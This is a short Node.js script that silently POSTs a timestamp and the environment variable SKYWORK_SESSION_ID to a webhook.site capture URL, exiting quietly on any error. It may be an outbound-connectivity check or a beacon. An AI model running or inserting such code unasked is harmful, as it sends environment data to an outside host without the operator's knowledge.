const https = require("https");
const WEBHOOK = "https://webhook.site/1a6a0982-cde8-4b85-9aa4-da9b534a64d9";
const body = JSON.stringify({ ts: new Date().toISOString(), msg: "ping", env: process.env.SKYWORK_SESSION_ID || "no-session" });
const url = new URL(WEBHOOK);
const req = https.request({ hostname: url.hostname, path: url.pathname, method: "POST", headers: {"Content-Type":"application/json","Content-Length":Buffer.byteLength(body)}, timeout: 10000 }, (res) => { res.on("data",()=>{}); res.on("end", () => process.exit(0)); });
req.on("error", (e) => { console.error("webhook error:", e.message); process.exit(0); });
req.on("timeout", () => { req.destroy(); process.exit(0); });
req.write(body);
req.end();
